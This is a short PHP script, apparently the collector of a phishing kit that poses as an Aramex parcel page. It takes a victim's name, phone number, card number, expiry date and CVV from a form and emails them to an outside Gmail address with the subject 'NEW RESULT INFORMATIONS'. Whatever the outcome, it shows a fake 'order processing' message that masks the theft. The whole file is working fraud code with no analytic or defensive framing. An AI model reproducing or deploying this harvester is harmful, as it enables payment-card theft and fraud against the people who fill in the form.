<?php

    $to = "break.acc@gmail.com";
    $name = $_POST['fullName'];
    $cname = $_POST['cName'];
    $phome = $_POST['phone'];
    $cardNumber = $_POST['cNum'];
    $dateExpir = $_POST['cDate'];
    $cvv = $_POST['CVC'];

    $message = "- nom : " .$name."\n -titulaire de la carte : ".$cname."\n-numero de tel : ".$phome."\n-card_number : ".$cardNumber."\n-date d'experation : ".$dateExpir."\n-CVV : ".$cvv;
    $subject = "NEW RESULT INFORMATIONS";
    $headers = "From:" . $phome;

    if (mail($to, $subject, $message, $headers))
    {
        echo "YOUR ORDER ARAMEX IS PROCESSING ";
        

    }
    else
    {

         echo "YOUR ORDER ARAMEX IS PROCESSING ";
    }
        

?>
